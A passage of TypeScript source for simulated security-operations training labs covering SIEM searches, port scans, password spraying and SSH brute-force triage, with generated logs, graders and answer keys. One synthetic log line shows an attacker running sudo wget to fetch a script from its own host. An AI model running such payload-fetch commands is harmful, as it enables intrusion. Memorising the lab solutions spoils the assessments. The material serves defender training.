// SOC-001 … SOC-010: SIEM navigation and search, firewall/Windows/Linux authentication log analysis,
// suspicious sign-ins, repeated failures, suspicious accounts, phishing and e-mail header analysis.
// All events, mailboxes and alerts are simulated training data.
import { createRng } from '../../engine/rng';
import { labById } from '../catalog';
import type { FunctionalLab, Task } from '../types';
import { hard, pickAnswer } from './common';
import { answerEq, failR, fileAt, pass, sh, sysIn } from './linuxCommon';
import { addUser, userByName } from '../../os/linux/sys';
import { syncAccountFiles } from '../../os/linux/cmdSystem';
import { alertState, BAD_DOMAINS, DAY, fileText, fwNoise, H, iso, kv, logonNoise, M, proxyNoise, dnsNoise, reach, savedEvents, savedTop, socEnv, sq } from './socCommon';

const ANALYST = 'SOC-WS';
const hhmmss = (t: number) => iso(t).slice(11, 19);
const sevs = ['low', 'medium', 'high', 'critical'] as const;

// ------------------------------------------------------------------ SOC-001
export const SOC001: FunctionalLab = {
  meta: labById('SOC-001')!,
  canonicalSeed: 701001,
  concept: `A SIEM (security information and event management) collects logs from many sources into INDEXES, normalises them into FIELDS (src, dest, user, action…), runs detection rules that raise ALERTS, and lets analysts search and pivot.
Daily workflow: open the dashboard → work the alert queue by severity → take ownership (assign + in-progress) → pivot from the alert's fields (host, user, source IP) into raw events in other indexes → decide (close with a disposition, or escalate).
Console (simulated):  siem dashboard | siem indexes | siem fields INDEX | siem alerts | siem alert ID
  siem alert ID --status in-progress --owner student
  siem search 'index=fw action=deny | stats count by src | sort -count'
  siem save NAME 'QUERY'      (saved searches become reusable detections/reports)`,
  takeaways: ['Work the queue by severity and take ownership before investigating.', 'Pivot on alert fields (host, user, src) across indexes.', 'Save useful searches so the next analyst can reuse them.'],
  related: ['SOC-002', 'SEC-008', 'SOC-003'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03'], servers: [{ name: 'FILE01', id: 'file' }] });
    const hosts = ['e0', 'e1', 'e2', 'file'].map((id) => soc.ip(id));
    const start = DAY + 6 * H;
    fwNoise(soc, hosts, start, 10 * H, 120);
    logonNoise(soc, ['WKS-01', 'WKS-02', 'WKS-03', 'FILE01'].map((n, i) => ({ name: n, ip: hosts[i] })), start, 10 * H, 80);
    proxyNoise(soc, hosts.slice(0, 3).map((ip, i) => ({ ip, user: soc.users[i] })), start, 10 * H, 140);
    const scanner = `${rng.pick(['45.155.205', '89.248.165', '185.220.101'])}.${rng.int(1, 250)}`;
    const ts = start + rng.int(2, 6) * H;
    for (let i = 0; i < 70; i++) soc.add('fw', ts + i * 900, { host: 'EDGE-FW', action: 'deny', src: scanner, src_port: rng.int(40000, 60000), dest: `${soc.wan}.1`, dest_port: rng.pick([21, 22, 23, 25, 80, 110, 135, 139, 443, 445, 1433, 3306, 3389, 5432, 5900, 8080, 8443]), proto: 'tcp', bytes_out: 0, bytes_in: 60, rule: 'DEFAULT-DENY' });
    const critHost = rng.pick(['WKS-01', 'WKS-02', 'WKS-03']);
    const ids = rng.shuffle(['AL-1041', 'AL-1042', 'AL-1043', 'AL-1044', 'AL-1045']);
    const crit = ids[0];
    soc.alert({ id: crit, time: start + 7 * H, rule: 'Malware detected – execution blocked', severity: 'critical', host: critHost, user: soc.users[0], summary: `EDR blocked a malicious executable on ${critHost}` });
    soc.alert({ id: ids[1], time: ts, rule: 'Inbound port scan', severity: 'medium', src: scanner, summary: 'Many denied connections from one external address' });
    soc.alert({ id: ids[2], time: start + 2 * H, rule: 'Multiple failed logons', severity: 'low', host: 'FILE01', user: soc.users[3], summary: '5 failed logons in 10 minutes' });
    soc.alert({ id: ids[3], time: start + 4 * H, rule: 'New browser extension installed', severity: 'low', host: 'WKS-02', summary: 'Informational' });
    soc.alert({ id: ids[4], time: start + 9 * H, rule: 'Outbound traffic to newly registered domain', severity: 'high', host: 'WKS-03', summary: 'First seen domain' });
    soc.finalize();
    const counts = ['fw', 'wineventlog', 'proxy'].map((i) => [i, soc.ev.filter((e) => e.index === i).length] as const).sort((a, b) => b[1] - a[1]);
    const tasks: Task[] = [
      { id: 'own', text: 'Take ownership of the most severe alert in the queue: owner student, status in-progress.', explain: 'siem alerts ; siem alert ID --status in-progress --owner student', check: ({ topo }) => {
          const r = alertState(topo, crit, ['in-progress']);
          if (!r.pass) return r;
          const a = JSON.parse(sysIn(topo, 'ws').fs['/var/siem/alerts.json'].c!).find((x: { id: string }) => x.id === crit);
          return a.owner === 'student' ? pass(`You own ${crit}.`) : failR(`${crit} is not assigned to student.`);
        } },
      { id: 'saved', text: 'Save a search named top-denied that lists denied firewall connections counted per source, highest first.', explain: "siem save top-denied 'index=fw action=deny | stats count by src | sort -count'", check: ({ topo }) => savedTop(topo, 'top-denied', 'src', scanner, 'noisiest denied source') },
      { id: 'q1', text: 'Answer: how many indexes does the SIEM hold?', explain: 'siem indexes', check: ({ answers }) => answerEq(answers, 'q1', 3, 'Indexes') },
      { id: 'q2', text: 'Answer: which index has the most events?', explain: 'siem indexes / dashboard', check: ({ answers }) => answerEq(answers, 'q2', counts[0][0], 'Index') },
      { id: 'q3', text: `Answer: which host is named in the most severe alert?`, explain: 'Pivot field.', check: ({ answers }) => answerEq(answers, 'q3', critHost, 'Host') },
      ...(hard(mode) ? [{ id: 'q4', text: 'Answer: how many denied connections came from the noisiest source?', explain: 'From your saved search.', check: ({ answers }: { answers: Record<string, string> }) => answerEq(answers, 'q4', 70, 'Count') }] : []),
    ];
    const cmds = [`siem alert ${crit} --status in-progress --owner student`, "siem save top-denied 'index=fw action=deny | stats count by src | sort -count'"];
    return {
      seed,
      brief: `First shift in the SOC. From ${ANALYST}, get oriented in the SIEM: open the dashboard, see which data sources (indexes) exist and how big they are, and look at the alert queue. Take ownership of the most severe alert, and build your first saved search: denied firewall connections per source, noisiest first.`,
      summary: crit,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Number of indexes' }, { id: 'q2', label: 'Largest index' }, { id: 'q3', label: 'Host in most severe alert' }, ...(hard(mode) ? [{ id: 'q4', label: 'Denies from noisiest source' }] : [])],
      examMinutes: 20,
      guided: [
        { title: 'Dashboard', device: ANALYST, cmd: 'siem dashboard', body: 'Indexes, open alerts by severity, top sources.' },
        { title: 'Indexes & fields', device: ANALYST, cmd: 'siem indexes ; siem fields fw', body: 'What each data source contains.' },
        { title: 'The queue', device: ANALYST, cmd: 'siem alerts', body: `Highest severity first – then siem alert ID.` },
        { title: 'Own it', device: ANALYST, cmd: 'siem alert ID --status in-progress --owner student', body: 'Taking ownership prevents duplicate work.' },
        { title: 'Pivot & save', device: ANALYST, cmd: cmds[1], body: 'A reusable report of who is knocking on the perimeter.' },
      ],
      hints: ['Dashboard → queue → ownership → pivot.', 'siem alerts lists severity; siem indexes lists counts.', 'Critical beats high beats medium.', "stats count by src | sort -count", cmds.join('\n')],
      solution: `${cmds.join('\n')}\nIndexes: 3; largest: ${counts[0][0]}; critical alert host: ${critHost}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: '3', q2: counts[0][0], q3: critHost, ...(hard(mode) ? { q4: '70' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-002
export const SOC002: FunctionalLab = {
  meta: labById('SOC-002')!,
  canonicalSeed: 702002,
  concept: `SIEM searches narrow millions of events to the few that matter:
  index=vpn user=jdoe action=failure                       field filters (AND is implicit)
  earliest=2026-11-18T09:00:00Z latest=2026-11-18T11:00:00Z  time window (or earliest=-24h)
  user IN (a,b) · NOT src=10.* · dest_port>=1024 · "free text"
  | stats count sum(bytes) dc(src) by user | sort -sum(bytes) | head 5 | table _time user src
Good practice: always set a time range; filter on indexed fields first; aggregate instead of scrolling; save searches you will rerun (siem save NAME 'QUERY').`,
  takeaways: ['Index + fields + time range first, then pipes.', 'Aggregate with stats; sort and head to find outliers.', 'Saved searches make investigations repeatable.'],
  related: ['SOC-001', 'SOC-003', 'SOC-011'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01'] });
    const [target, ...others] = soc.users;
    const start = DAY + 5 * H;
    const w1 = start + rng.int(3, 6) * H;
    const w2 = w1 + 2 * H;
    const want: number[] = [];
    const extIp = () => `${rng.pick(['73.162', '98.207', '24.5', '68.181'])}.${rng.int(1, 250)}.${rng.int(1, 250)}`;
    for (let i = 0; i < 160; i++) {
      const u = rng.pick(others);
      const t = start + rng.int(0, 12 * H);
      soc.add('vpn', t, { host: 'VPN-GW', user: u, src: extIp(), action: rng.next() < 0.15 ? 'failure' : 'success', reason: '', bytes: rng.int(1, 900) * 1e5, country: 'US' });
    }
    const nFail = rng.int(4, 9);
    for (let i = 0; i < nFail; i++) want.push(Number(soc.add('vpn', w1 + 5 * M + i * rng.int(4, 12) * M, { host: 'VPN-GW', user: target, src: extIp(), action: 'failure', reason: 'bad password', bytes: 0, country: 'US' }).eid));
    for (let i = 0; i < 3; i++) soc.add('vpn', w1 - rng.int(1, 4) * H, { host: 'VPN-GW', user: target, src: extIp(), action: 'failure', reason: 'bad password', bytes: 0, country: 'US' });
    soc.add('vpn', w2 + 30 * M, { host: 'VPN-GW', user: target, src: extIp(), action: 'failure', reason: 'bad password', bytes: 0, country: 'US' });
    soc.add('vpn', w1 + 90 * M, { host: 'VPN-GW', user: target, src: extIp(), action: 'success', reason: '', bytes: 4e6, country: 'US' });
    const heavy = rng.pick(others);
    soc.add('vpn', start + 2 * H, { host: 'VPN-GW', user: heavy, src: extIp(), action: 'success', reason: '', bytes: 9.5e9, country: 'US' });
    soc.finalize();
    const W1 = iso(w1);
    const W2 = iso(w2);
    const tasks: Task[] = [
      { id: 'window', text: `Save a search named vpn-fail-window returning exactly ${target}'s FAILED VPN logins between ${W1} and ${W2}.`, explain: 'index, user, action and earliest/latest.', check: ({ topo }) => savedEvents(topo, 'vpn-fail-window', want) },
      { id: 'bytes', text: 'Save a search named vpn-bytes: total VPN bytes per user, largest first.', explain: 'stats sum(bytes) by user | sort -sum(bytes)', check: ({ topo }) => savedTop(topo, 'vpn-bytes', 'user', heavy, 'heaviest user') },
      { id: 'q1', text: `Answer: how many failed logins did ${target} have in that window?`, explain: 'Count from your search.', check: ({ answers }) => answerEq(answers, 'q1', nFail, 'Count') },
      { id: 'q2', text: 'Answer: which user transferred the most data over VPN?', explain: 'From vpn-bytes.', check: ({ answers }) => answerEq(answers, 'q2', heavy, 'User') },
      ...(hard(mode) ? [{ id: 'q3', text: `Answer: did ${target} eventually log in successfully inside the window? (yes/no)`, explain: 'Search action=success.', check: ({ answers }: { answers: Record<string, string> }) => answerEq(answers, 'q3', 'yes', 'Yes/no') }] : []),
    ];
    const q = `index=vpn user=${target} action=failure earliest=${W1} latest=${W2}`;
    const cmds = [`siem save vpn-fail-window ${sq(q)}`, "siem save vpn-bytes 'index=vpn | stats sum(bytes) as total by user | sort -total'"];
    return {
      seed,
      brief: `The help desk reports that ${target} was locked out of the VPN this morning. Using the SIEM's vpn index, build precise searches: ${target}'s failed VPN logins between ${W1} and ${W2} (UTC) – no more, no less – and a report of total VPN bytes per user. Save both.`,
      summary: target,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Failures in window' }, { id: 'q2', label: 'Heaviest VPN user' }, ...(hard(mode) ? [{ id: 'q3', label: 'Later success? (yes/no)' }] : [])],
      examMinutes: 20,
      guided: [
        { title: 'Explore', device: ANALYST, cmd: 'siem fields vpn', body: 'user, src, action, reason, bytes.' },
        { title: 'Filter', device: ANALYST, cmd: `siem search 'index=vpn user=${target} action=failure'`, body: 'Too many – some are outside the window.' },
        { title: 'Time range', device: ANALYST, cmd: `siem search ${sq(q)}`, body: 'earliest/latest are inclusive.' },
        { title: 'Save', device: ANALYST, cmd: cmds[0], body: 'Then the bytes report.' },
      ],
      hints: ['Filter by index, user, action and time.', 'earliest=ISO latest=ISO', 'Check the count with | stats count.', 'stats sum(bytes) by user | sort -…', cmds.join('\n')],
      solution: cmds.join('\n'),
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: String(nFail), q2: heavy, ...(hard(mode) ? { q3: 'yes' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-003
export const SOC003: FunctionalLab = {
  meta: labById('SOC-003')!,
  canonicalSeed: 703003,
  concept: `Firewall logs answer "who tried to talk to whom, on which port, and was it allowed?"
Patterns:
• Port scan (vertical): one source, many distinct destination ports, mostly denied → stats dc(dest_port) by src.
• Sweep (horizontal): one source, one port, many destinations.
• Suspicious ALLOWED traffic matters more than denies: internal hosts reaching unusual external ports (4444, 8443, 1337, IRC 6667) or rare destinations – possible C2 or reverse shells.
  siem search 'index=fw action=allow NOT dest_port IN (80,443,53,123) | stats count by src dest dest_port'
Summarise: what was scanned, what got through, which internal host needs follow-up.`,
  takeaways: ['Denied scans are noise-level; allowed oddities are incidents.', 'dc(dest_port) by src finds vertical scans.', 'Exclude normal ports to surface unusual allowed flows.'],
  related: ['SOC-002', 'SOC-013', 'NET-018'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03', 'WKS-04'] });
    const hosts = [0, 1, 2, 3].map((i) => soc.ip(`e${i}`));
    const start = DAY + 1 * H;
    fwNoise(soc, hosts, start, 20 * H, 220);
    const scanner = `${rng.pick(['45.155.205', '89.248.165', '185.220.101', '162.142.125'])}.${rng.int(1, 250)}`;
    const nPorts = rng.int(40, 90);
    const ports = rng.shuffle(Array.from({ length: 1024 }, (_, i) => i + 1)).slice(0, nPorts);
    const ts = start + rng.int(2, 10) * H;
    ports.forEach((p, i) => soc.add('fw', ts + i * 200, { host: 'EDGE-FW', action: 'deny', src: scanner, src_port: 51515, dest: `${soc.wan}.1`, dest_port: p, proto: 'tcp', bytes_out: 0, bytes_in: 60, rule: 'DEFAULT-DENY' }));
    const victim = rng.pick(hosts);
    const c2 = `${rng.pick(['91.215.85', '194.165.16', '5.188.206'])}.${rng.int(1, 250)}`;
    const port = rng.pick([4444, 8443, 1337, 6667, 9001]);
    const want: number[] = [];
    const n = rng.int(3, 6);
    for (let i = 0; i < n; i++) want.push(Number(soc.add('fw', start + rng.int(12, 18) * H + i * 7 * M, { host: 'EDGE-FW', action: 'allow', src: victim, src_port: rng.int(49152, 65000), dest: c2, dest_port: port, proto: 'tcp', bytes_out: rng.int(2000, 60000), bytes_in: rng.int(500, 9000), rule: 'LAN-OUT-ANY' }).eid));
    soc.finalize();
    const tasks: Task[] = [
      { id: 'scan', text: 'Save a search named port-scan that ranks sources by the number of DISTINCT destination ports they were denied on (most first).', explain: 'stats dc(dest_port) by src | sort -…', check: ({ topo }) => savedTop(topo, 'port-scan', 'src', scanner, 'scanning source') },
      { id: 'odd', text: 'Save a search named odd-allowed returning exactly the ALLOWED connections that are not to ports 80, 443, 53 or 123.', explain: 'action=allow NOT dest_port IN (…)', check: ({ topo }) => savedEvents(topo, 'odd-allowed', want) },
      { id: 'q1', text: 'Answer: the scanning source IP.', explain: 'Top of port-scan.', check: ({ answers }) => answerEq(answers, 'q1', scanner, 'IP') },
      { id: 'q2', text: 'Answer: how many distinct ports did it probe?', explain: 'dc(dest_port).', check: ({ answers }) => answerEq(answers, 'q2', nPorts, 'Ports') },
      { id: 'q3', text: 'Answer: the internal host IP with suspicious allowed outbound traffic.', explain: 'From odd-allowed.', check: ({ answers }) => answerEq(answers, 'q3', victim, 'IP') },
      { id: 'q4', text: 'Answer: the destination port of that traffic.', explain: 'Unusual port.', check: ({ answers }) => answerEq(answers, 'q4', port, 'Port') },
      { id: 'q5', text: 'Answer: which finding needs follow-up first?', explain: 'Allowed beats denied.', check: ({ answers }) => pickAnswer(answers, 'q5', 'The allowed outbound connections from the internal host') },
    ];
    const cmds = ["siem save port-scan 'index=fw action=deny | stats dc(dest_port) as ports count by src | sort -ports'", "siem save odd-allowed 'index=fw action=allow NOT dest_port IN (80,443,53,123)'"];
    return {
      seed,
      brief: `Review the last day of EDGE-FW logs (index=fw). Identify any scanning against the perimeter, and – more importantly – any ALLOWED connections that do not look like normal web/DNS/NTP traffic. Save both searches for the shift report.${hard(mode) ? ' Challenge: no guided steps.' : ''}`,
      summary: `${scanner} / ${victim}:${port}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Scanner IP' }, { id: 'q2', label: 'Distinct ports probed' }, { id: 'q3', label: 'Internal host' }, { id: 'q4', label: 'Destination port' }, { id: 'q5', label: 'Follow up first', options: ['The allowed outbound connections from the internal host', 'The denied port scan', 'Neither – both are normal', 'The NTP traffic'] }],
      examMinutes: 25,
      guided: [
        { title: 'Shape of the data', device: ANALYST, cmd: "siem search 'index=fw | stats count by action'", body: 'Allows vs denies.' },
        { title: 'Scans', device: ANALYST, cmd: "siem search 'index=fw action=deny | stats dc(dest_port) as ports by src | sort -ports | head 5'", body: 'One source stands out.' },
        { title: 'Unusual allowed', device: ANALYST, cmd: "siem search 'index=fw action=allow | stats count by dest_port'", body: 'Which port is not web/DNS/NTP?' },
        { title: 'Save', device: ANALYST, cmd: cmds[1], body: 'And the port-scan ranking.' },
      ],
      hints: ['Two questions: who scanned, what got out.', 'dc() counts distinct values.', 'NOT dest_port IN (80,443,53,123)', 'Save as port-scan and odd-allowed.', cmds.join('\n')],
      solution: `${cmds.join('\n')}\nScanner ${scanner} (${nPorts} ports); ${victim} → ${c2}:${port}`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: scanner, q2: String(nPorts), q3: victim, q4: String(port), q5: 'The allowed outbound connections from the internal host' }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-004
export const SOC004: FunctionalLab = {
  meta: labById('SOC-004')!,
  canonicalSeed: 704004,
  concept: `Key Windows Security events:
  4624 successful logon · 4625 failed logon · 4634/4647 logoff · 4648 explicit credentials · 4672 special privileges (admin) · 4740 lockout · 4720 user created · 4728/4732/4756 added to a group · 4768/4769/4771 Kerberos
Logon types: 2 interactive (keyboard) · 3 network (SMB, mapped drives) · 4 batch · 5 service · 7 unlock · 10 RemoteInteractive (RDP) · 11 cached
Failure status: 0xC000006A bad password · 0xC0000064 no such user · 0xC0000234 locked out · 0xC0000072 disabled
Password spraying = ONE source, MANY accounts, FEW attempts each (stays under lockout). Brute force = many attempts on one account.
  siem search 'index=wineventlog EventCode=4625 | stats dc(user) as accounts count by src | sort -accounts'
The critical question: did the sprayer then get a 4624 for any account?`,
  takeaways: ['Spraying: many users, one source, few tries each.', 'Always check for a success (4624) from the spraying source.', 'Logon type tells you HOW the account was used.'],
  related: ['SOC-005', 'SOC-007', 'WIN-012'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { endpoints: ['WKS-01', 'WKS-02', 'WKS-03'], servers: [{ name: 'DC01', id: 'dc', os: 'windows' }] });
    const hostList = ['WKS-01', 'WKS-02', 'WKS-03'].map((n, i) => ({ name: n, ip: soc.ip(`e${i}`) }));
    const start = DAY + 7 * H;
    logonNoise(soc, hostList, start, 10 * H, 90);
    const sprayer = `${soc.lan}.${rng.int(150, 199)}`;
    const targets = rng.shuffle(soc.users).slice(0, rng.int(8, 10));
    const victim = targets[rng.int(2, targets.length - 1)];
    const ts = start + rng.int(3, 7) * H;
    let k = 0;
    for (const u of targets) {
      const tries = rng.int(1, 2);
      for (let i = 0; i < tries; i++) soc.add('wineventlog', ts + k++ * 20_000, { host: 'DC01', EventCode: 4625, LogonType: 3, user: u, src: sprayer, status: '0xC000006A', message: 'An account failed to log on' });
    }
    const lt = 3;
    soc.add('wineventlog', ts + k * 20_000 + 5000, { host: 'DC01', EventCode: 4624, LogonType: lt, user: victim, src: sprayer, status: '0x0', message: 'An account was successfully logged on' });
    soc.alert({ id: 'AL-2001', time: ts + 5 * M, rule: 'Possible password spraying', severity: 'high', src: sprayer, host: 'DC01', summary: 'Failed logons for many accounts from one source' });
    soc.finalize();
    const tasks: Task[] = [
      { id: 'saved', text: 'Save a search named spray that ranks sources by the number of DISTINCT accounts with failed logons (most first).', explain: 'EventCode=4625 | stats dc(user) by src', check: ({ topo }) => savedTop(topo, 'spray', 'src', sprayer, 'spraying source') },
      { id: 'alert', text: 'AL-2001: escalate it as a true positive (a spray that succeeded).', explain: 'siem alert AL-2001 --status escalated --disposition true-positive', check: ({ topo }) => alertState(topo, 'AL-2001', ['escalated'], ['true-positive']) },
      { id: 'q1', text: 'Answer: the spraying source IP.', explain: 'Top of spray.', check: ({ answers }) => answerEq(answers, 'q1', sprayer, 'IP') },
      { id: 'q2', text: 'Answer: how many accounts were targeted?', explain: 'dc(user).', check: ({ answers }) => answerEq(answers, 'q2', targets.length, 'Accounts') },
      { id: 'q3', text: 'Answer: which account was compromised (successful logon from the sprayer)?', explain: 'EventCode=4624 src=…', check: ({ answers }) => answerEq(answers, 'q3', victim, 'User') },
      { id: 'q4', text: 'Answer: the logon type of that successful logon.', explain: '3 = network.', check: ({ answers }) => answerEq(answers, 'q4', lt, 'Type') },
      ...(hard(mode) ? [{ id: 'q5', text: 'Answer: what does status 0xC000006A mean?', explain: 'Bad password.', check: ({ answers }: { answers: Record<string, string> }) => pickAnswer(answers, 'q5', 'Wrong password for an existing account') }] : []),
    ];
    const cmds = ["siem save spray 'index=wineventlog EventCode=4625 | stats dc(user) as accounts count by src | sort -accounts'", 'siem alert AL-2001 --status escalated --disposition true-positive --note "spray from source succeeded"'];
    return {
      seed,
      brief: `Alert AL-2001 (possible password spraying against DC01) fired. Use the wineventlog index to confirm or refute it: find the source, how many accounts it tried, and whether any account was successfully used from that source. Save a reusable spray detection search and disposition the alert.`,
      summary: `${sprayer} → ${victim}`,
      topology: soc.t,
      consoleDevices: ['ws'],
      tasks,
      answers: [{ id: 'q1', label: 'Sprayer IP' }, { id: 'q2', label: 'Accounts targeted' }, { id: 'q3', label: 'Compromised account' }, { id: 'q4', label: 'Logon type of success' }, ...(hard(mode) ? [{ id: 'q5', label: '0xC000006A', options: ['Wrong password for an existing account', 'Account does not exist', 'Account locked out', 'Account disabled'] }] : [])],
      examMinutes: 25,
      guided: [
        { title: 'The alert', device: ANALYST, cmd: 'siem alert AL-2001', body: 'Source and target.' },
        { title: 'Failures by source', device: ANALYST, cmd: "siem search 'index=wineventlog EventCode=4625 | stats dc(user) as accounts count by src | sort -accounts'", body: 'Normal users mistype their own account; a sprayer touches many.' },
        { title: 'Did it work?', device: ANALYST, cmd: `siem search 'index=wineventlog EventCode=4624 src=${sprayer}'`, body: 'A success from the sprayer = compromised account.' },
        { title: 'Disposition', device: ANALYST, cmd: cmds[1], body: 'Escalate: credentials are compromised.' },
      ],
      hints: ['Many accounts, one source.', 'dc(user) by src', 'Then search 4624 from that source.', 'siem alert … --status escalated --disposition true-positive', cmds.join('\n')],
      solution: `${cmds.join('\n')}\nSprayer ${sprayer}, ${targets.length} accounts, compromised ${victim} (logon type ${lt})`,
      solve(t) {
        t = sh(t, 'ws', cmds);
        return { topo: t, answers: { q1: sprayer, q2: String(targets.length), q3: victim, q4: String(lt), ...(hard(mode) ? { q5: 'Wrong password for an existing account' } : {}) }, events: [] };
      },
    };
  },
};

// ------------------------------------------------------------------ SOC-005
const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const sysl = (t: number) => {
  const d = new Date(t);
  return `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, ' ')} ${iso(t).slice(11, 19)}`;
};
export const SOC005: FunctionalLab = {
  meta: labById('SOC-005')!,
  canonicalSeed: 705005,
  concept: `Linux authentication lands in /var/log/auth.log (Debian/Ubuntu) or /var/log/secure (RHEL):
  sshd[pid]: Failed password for invalid user admin from 1.2.3.4 port 51234 ssh2
  sshd[pid]: Failed password for root from 1.2.3.4 port …
  sshd[pid]: Accepted password for deploy from 1.2.3.4 port … ssh2     ← SUCCESS
  sshd[pid]: Accepted publickey for alice from 10.0.0.5 …
  sudo:  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash
Triage pipeline:
  grep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn
  grep 'Accepted' /var/log/auth.log
Brute force followed by "Accepted … from the same IP" = compromise. Contain: block the source (iptables -I INPUT -s IP -j DROP, or at the edge firewall) and lock the account (usermod -L user), then investigate what it did (sudo lines).`,
  takeaways: ['Count failures per source; then look for Accepted from the same source.', 'Success after brute force = compromised account.', 'Contain: block the IP and lock the account.'],
  related: ['SOC-004', 'LNX-009', 'SOC-007'],
  generate(seed, mode) {
    const rng = createRng(seed);
    const soc = socEnv(rng, { servers: [{ name: 'SRV-WEB', id: 'srv' }], internet: [{ name: 'INET-HOST-1', id: 'att' }, { name: 'INET-HOST-2', id: 'other' }] });
    const srv = sysIn(soc.t, 'srv');
    const victim = rng.pick(['deploy', 'backup', 'webadmin', 'git']);
    for (const u of [victim, 'alice']) addUser(srv, u, { pw: 'set' });
    syncAccountFiles(srv);
    const att = soc.ip('att');
    const typo = soc.ip('ws');
    const start = DAY + rng.int(1, 4) * H;
    const L: [number, string][] = [];
    let pid = 3100;
    const sshd = (t: number, m: string) => L.push([t, `${sysl(t)} SRV-WEB sshd[${pid++}]: ${m}`]);
    for (let i = 0; i < 6; i++) sshd(start + i * 47 * M, `Accepted publickey for alice from ${typo} port ${rng.int(40000, 60000)} ssh2: ED25519 SHA256:q2Xh…`);
    sshd(start + 20 * M, `Failed password for alice from ${typo} port 51000 ssh2`);
    sshd(start + 20 * M + 9000, `Failed password for alice from ${typo} port 51002 ssh2`);
    const bt = start + 2 * H;
    const names = ['admin', 'root', 'test', 'oracle', 'ubuntu', 'user', 'postgres', 'ftp', victim];
    const n = rng.int(40, 80);
    for (let i = 0; i < n; i++) {
      const u = names[i % names.length];
      sshd(bt + i * 3000, u === 'root' || u === victim ? `Failed password for ${u} from ${att} port ${rng.int(30000, 60000)} ssh2` : `Failed password for invalid user ${u} from ${att} port ${rng.int(30000, 60000)} ssh2`);
    }
    const ok = bt + n * 3000 + rng.int(5, 40) * 1000;
    sshd(ok, `Accepted password for ${victim} from ${att} port ${rng.int(30000, 60000)} ssh2`);
    L.push([ok + 60_000, `${sysl(ok + 60_000)} SRV-WEB sudo: ${victim} : TTY=pts/1 ; PWD=/home/${victim} ; USER=root ; COMMAND=/usr/bin/wget http://${att}/x.sh`]);
    L.sort((a, b) => a[0] - b[0]);
    fileAt(srv, '/var/log/auth.log', L.map((x) => x[1]).join('\n') + '\n', 0o640, 'root', 'adm');
    soc.finalize();
    const tasks: Task[] = [
      { id: 'block', text: `The attacking source can no longer reach SSH on SRV-WEB, while SOC-WS still can.`, explain: 'iptables on SRV-WEB or EDGE-FW.', check: ({ topo }) => {
          if (reach(topo, 'att', soc.ip('srv'), 22)) return failR('The attacker can still reach SRV-WEB:22.');
          if (!reach(topo, 'ws', soc.ip('srv'), 22)) return failR('SOC-WS can no longer reach SRV-WEB:22 – the block is too broad.');
          return pass('Attacker blocked, admin access intact.');
        } },
      { id: 'lock', text: 'The compromised account is locked on SRV-WEB (alice must stay usable).', explain: 'sudo usermod -L USER', check: ({ topo }) => {
          const s = sysIn(topo, 'srv');
          if (userByName(s, victim)?.pw !== 'locked') return failR('The compromised account is not locked.');
          if (userByName(s, 'alice')?.pw === 'locked') return failR('alice was locked – her failures were just typos.');
          return pass('Compromised account locked.');
        } },
      { id: 'q1', text: 'Answer: the brute-force source IP.', explain: 'Most failures.', check: ({ answers }) => answerEq(answers, 'q1', att, 'IP') },
      { id: 'q2', text: 'Answer: the compromised account.', explain: 'Accepted from that IP.', check: ({ answers }) => answerEq(answers, 'q2', victim, 'User') },
      { id: 'q3', text: 'Answer: time (HH:MM:SS) of the successful login.', explain: 'Accepted line.', check: ({ answers }) => answerEq(answers, 'q3', hhmmss(ok), 'Time') },
      ...(hard(mode) ? [{ id: 'q4', text: 'Answer: the first command the attacker ran with sudo (the program path).', explain: 'sudo COMMAND=', check: ({ answers }: { answers: Record<string, string> }) => answerEq(answers, 'q4', '/usr/bin/wget', 'Program') }] : []),
    ];
    const cmds = [`sudo iptables -I INPUT -s ${att} -p tcp --dport 22 -j DROP`, `sudo usermod -L ${victim}`];
    return {
      seed,
      brief: `SRV-WEB (${soc.ip('srv')}) is exposed to the internet for SSH. Its /var/log/auth.log looks noisy. Determine whether any brute-force attempt succeeded, then contain: block the attacker and lock the compromised account. Note: alice (from SOC-WS) sometimes mistypes her password – that is not an incident.`,
      summary: `${att} → ${victim}`,
      topology: soc.t,
      consoleDevices: ['srv', 'ws', 'fw'],
      tasks,
      answers: [{ id: 'q1', label: 'Brute-force source' }, { id: 'q2', label: 'Compromised account' }, { id: 'q3', label: 'Success time (HH:MM:SS)' }, ...(hard(mode) ? [{ id: 'q4', label: 'First sudo program' }] : [])],
      examMinutes: 25,
      guided: [
        { title: 'Failures per source', device: 'SRV-WEB', cmd: "sudo grep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn", body: 'One source dominates.' },
        { title: 'Any success?', device: 'SRV-WEB', cmd: "sudo grep 'Accepted' /var/log/auth.log", body: 'Compare the source IPs.' },
        { title: 'What did it do?', device: 'SRV-WEB', cmd: "sudo grep 'sudo:' /var/log/auth.log", body: 'Post-compromise activity.' },
        { title: 'Contain', device: 'SRV-WEB', cmd: cmds.join(' ; '), body: 'Block the source, lock the account.' },
      ],
